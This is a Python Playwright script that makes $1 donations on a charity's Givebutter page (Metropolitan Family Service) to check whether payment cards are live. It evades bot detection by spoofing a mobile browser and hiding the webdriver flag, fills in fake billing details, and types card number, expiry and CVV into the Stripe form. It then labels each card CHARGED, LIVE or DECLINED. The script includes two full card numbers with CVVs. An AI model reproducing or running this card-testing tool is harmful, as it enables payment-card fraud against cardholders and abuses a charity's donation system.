import asyncio
import json
import random
import sys
import time
from playwright.async_api import async_playwright

sys.stdout.reconfigure(line_buffering=True)


async def check_givebutter(card_input):
    parts = card_input.replace("/", "|").split("|")
    if len(parts) < 4:
        return {"status": "ERROR", "message": "Invalid Format"}

    cc, mm, yy, cvv = parts[0].strip(), parts[1].strip(), parts[2].strip(), parts[3].strip()
    if len(yy) == 2:
        yy = "20" + yy

    async with async_playwright() as pw:
        browser = await pw.chromium.launch(headless=True, args=[
            "--no-sandbox", "--disable-setuid-sandbox", "--disable-dev-shm-usage",
            "--disable-blink-features=AutomationControlled"
        ])
        ctx = await browser.new_context(
            user_agent="Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
            viewport={"width": 412, "height": 915},
            locale="en-US",
            is_mobile=True,
            has_touch=True
        )
        await ctx.add_init_script("Object.defineProperty(navigator, 'webdriver', {get: () => undefined});")
        page = await ctx.new_page()

        all_responses = []
        final_state = {"status": None, "success_found": False, "insufficient_found": False}

        async def handle_response(response):
            url = response.url or ""
            try:
                if "stripe.com" in url or "campaign-api" in url:
                    try:
                        body = await response.text()
                    except:
                        body = ""
                    all_responses.append({
                        "url": url[:120],
                        "status": response.status,
                        "body": body[:500]
                    })
                    if "insufficient" in body.lower():
                        final_state["insufficient_found"] = True
                        final_state["status"] = "LIVE"
                        print(f"[!] INSUFFICIENT FUNDS detected!", flush=True)
            except:
                pass

        page.on("response", handle_response)

        start_time = time.time()

        try:
            print("[*] Opening Givebutter...", flush=True)
            await page.goto("https://givebutter.com/embed/c/mfspdx", wait_until="networkidle", timeout=60000)

            target_frame = None
            for _ in range(40):
                for f in page.frames:
                    if "givebutter.com" in (f.url or "") and "embed" in (f.url or ""):
                        target_frame = f
                        break
                if target_frame:
                    break
                await page.wait_for_timeout(500)

            if not target_frame:
                return {"status": "ERROR", "message": "Givebutter iframe not found"}

            print("[+] Givebutter iframe loaded", flush=True)
            await page.wait_for_timeout(5000)

            # ============================================================
            # STEP 1: Choose amount
            # ============================================================
            print("[*] Step 1: Filling email + amount...", flush=True)
            try:
                amount_input = target_frame.locator('input#amountOtherInput').first
                if await amount_input.count() > 0:
                    await amount_input.click()
                    await amount_input.fill("")
                    await amount_input.type("1", delay=50)
                    print("[+] Amount = 1", flush=True)
            except Exception as e:
                print(f"[!] Amount error: {e}", flush=True)

            # الإيميل لو موجود
            try:
                email_step1 = target_frame.locator('input[name="email"]:visible').first
                if await email_step1.count() > 0:
                    await email_step1.click()
                    await email_step1.fill(f"wafa{random.randint(1000, 9999)}@gmail.com")
                    print("[+] Email filled", flush=True)
            except:
                pass

            await page.wait_for_timeout(1000)

            print("[*] Step 1: Clicking Continue...", flush=True)
            try:
                btn = target_frame.locator('button[type="submit"]:has-text("Continue")').first
                if await btn.count() > 0:
                    await btn.click(timeout=5000)
                    print("[+] Step 1 Continue clicked", flush=True)
                    await page.wait_for_timeout(3000)
            except Exception as e:
                print(f"[!] Step 1 Continue error: {e}", flush=True)

            # ============================================================
            # STEP 2: Additional information
            # ============================================================
            print("[*] Step 2: Additional info...", flush=True)
            await page.wait_for_timeout(2000)

            # املأ الكومنت لو موجود
            try:
                comment = target_frame.locator('textarea[name="comment"], textarea[placeholder*="comment" i]').first
                if await comment.count() > 0:
                    await comment.click()
                    await comment.fill("Gfg")
                    print("[+] Comment filled", flush=True)
            except:
                pass

            await page.wait_for_timeout(1000)

            print("[*] Step 2: Clicking Continue...", flush=True)
            try:
                btn = target_frame.locator('button[type="submit"]:has-text("Continue")').first
                if await btn.count() > 0:
                    await btn.click(timeout=5000)
                    print("[+] Step 2 Continue clicked", flush=True)
                    await page.wait_for_timeout(3000)
            except Exception as e:
                print(f"[!] Step 2 Continue error: {e}", flush=True)

            # ============================================================
            # STEP 3: Summary (Payment)
            # ============================================================
            print("[*] Step 3: Payment page loaded, waiting for form...", flush=True)
            await page.wait_for_timeout(3000)

            # 1. الضغط على "Credit or debit card" الأول
            print("[*] Step 3: Selecting Credit/Debit Card...", flush=True)
            card_selected = False
            for sel in [
                'label:has-text("Credit or debit card")',
                'div:has-text("Credit or debit card")',
                'button:has-text("Credit or debit card")',
                'input[value="card"]',
                '#card',
            ]:
                try:
                    el = target_frame.locator(sel).first
                    if await el.count() > 0:
                        await el.click(force=True, timeout=5000)
                        print(f"[+] Credit/Debit card selected", flush=True)
                        card_selected = True
                        await page.wait_for_timeout(3000)
                        break
                except:
                    continue

            if not card_selected:
                print("[!] Could not select Credit/Debit card, trying #card...", flush=True)
                try:
                    card_radio = target_frame.locator('input#card').first
                    if await card_radio.count() > 0:
                        await card_radio.click(force=True)
                        print("[+] #card clicked", flush=True)
                        await page.wait_for_timeout(3000)
                except Exception as e:
                    print(f"[!] #card error: {e}", flush=True)

            await page.wait_for_timeout(2000)

            # 2. ملء البيانات
            print("[*] Step 3: Filling billing info...", flush=True)
            for field, value in [
                ('input[name="first_name"]', "Wafa"),
                ('input[name="last_name"]', "Bro"),
                ('input[name="email"]', f"wafa{random.randint(1000, 9999)}@gmail.com"),
                ('input[name="phone_raw"]', "2017756865"),
                ('input[name="address_1"]', "W232N2950 Roundy Cir E"),
                ('input[name="city"]', "Pewaukee"),
                ('input[name="zipcode"]', "53072"),
            ]:
                try:
                    el = target_frame.locator(field).first
                    if await el.count() > 0:
                        await el.click(force=True)
                        await el.fill("")
                        await el.type(value, delay=30)
                        print(f"[+] Filled {field.split(chr(34))[1] if chr(34) in field else field}", flush=True)
                except:
                    pass

            try:
                state_sel = target_frame.locator('select[name="state"]').first
                if await state_sel.count() > 0:
                    await state_sel.select_option("WI")
                    print("[+] State = WI", flush=True)
            except:
                pass

            await page.wait_for_timeout(2000)

            # 3. إدخال الكارت (Stripe iframe)
            print("[*] Step 3: Looking for Stripe card iframe...", flush=True)
            card_frame = None
            for _ in range(30):
                for f in page.frames:
                    if "js.stripe.com" in (f.url or "") and ("elements-inner-payment" in (f.url or "") or "elements-inner-card" in (f.url or "")):
                        card_frame = f
                        break
                if card_frame:
                    break
                await page.wait_for_timeout(1000)

            if card_frame:
                print("[+] Stripe iframe found", flush=True)
                await page.wait_for_timeout(2000)

                async def type_card(selectors, value):
                    for sel in selectors:
                        try:
                            loc = card_frame.locator(sel).first
                            if await loc.count() > 0:
                                await loc.click()
                                await page.keyboard.type(value, delay=100)
                                await page.keyboard.press("Tab")
                                await page.wait_for_timeout(500)
                                return True
                        except:
                            continue
                    return False

                print("[*] Typing card details...", flush=True)
                await type_card(['input[name="cardnumber"]', 'input[name="number"]', 'input[autocomplete="cc-number"]'], cc)
                await type_card(['input[name="exp-date"]', 'input[name="expiry"]', 'input[autocomplete="cc-exp"]'], f"{mm}/{yy[-2:]}")
                await type_card(['input[name="cvc"]', 'input[autocomplete="cc-csc"]'], cvv)
                print("[+] Card typed", flush=True)
            else:
                return {"status": "ERROR", "message": "Stripe card iframe not found"}

            await page.wait_for_timeout(2000)

            # 4. الضغط على Pay
            print("[*] Step 3: Clicking Pay...", flush=True)
            pay_clicked = False
            for btn_text in ["Pay $1.00", "Pay", "Donate", "Submit"]:
                try:
                    btn = target_frame.locator(f'button:has-text("{btn_text}")').last
                    if await btn.count() > 0 and await btn.is_visible():
                        await btn.click(timeout=5000)
                        print(f"[+] {btn_text} clicked", flush=True)
                        pay_clicked = True
                        break
                except:
                    pass

            if not pay_clicked:
                return {"status": "ERROR", "message": "Pay button not found"}

            # انتظار الرد (80 ثانية)
            print("[*] Waiting for final result (max 80s)...", flush=True)
            end_time = time.time() + 80
            while time.time() < end_time:
                try:
                    page_text = await target_frame.evaluate("() => document.body ? document.body.innerText : ''")
                    if "Thank you for supporting Metropolitan Family Service!" in page_text:
                        final_state["success_found"] = True
                        final_state["status"] = "CHARGED"
                        print("[+] SUCCESS found in page!", flush=True)
                        break
                except:
                    pass

                if final_state["status"] == "LIVE":
                    break

                await page.wait_for_timeout(1000)

            elapsed = round(time.time() - start_time, 2)
            print(f"[*] Done in {elapsed}s | Responses: {len(all_responses)}", flush=True)

            # التحليل النهائي
            if final_state["success_found"]:
                return {"status": "CHARGED", "message": "Thank you for supporting Metropolitan Family Service!", "time": elapsed}
            elif final_state["insufficient_found"]:
                return {"status": "LIVE", "message": "INSUFFICIENT_FUNDS", "time": elapsed}
            else:
                for r in reversed(all_responses):
                    if "campaign-api" in r["url"]:
                        try:
                            j = json.loads(r["body"])
                            if "errors" in j and j["errors"]:
                                err = j["errors"]
                                if isinstance(err, dict):
                                    msg = list(err.values())[0]
                                    if isinstance(msg, list):
                                        msg = msg[0]
                                else:
                                    msg = str(err[0])
                                return {"status": "DECLINED", "message": str(msg), "time": elapsed}
                        except:
                            pass
                return {"status": "DECLINED", "message": "No charge detected", "time": elapsed}

        except Exception as e:
            return {"status": "ERROR", "message": f"Exception: {str(e)[:150]}"}
        finally:
            await browser.close()


async def main():
    cards = [
        "4194997006354661|12|26|176",
        "4141700004947146|03|2027|689"
    ]

    for card in cards:
        print(f"\n{'=' * 60}", flush=True)
        print(f"[*] Checking: {card}", flush=True)
        print(f"{'=' * 60}", flush=True)
        result = await check_givebutter(card)
        print(f"\n[+] FINAL: {result}", flush=True)


if __name__ == "__main__":
    asyncio.run(main())
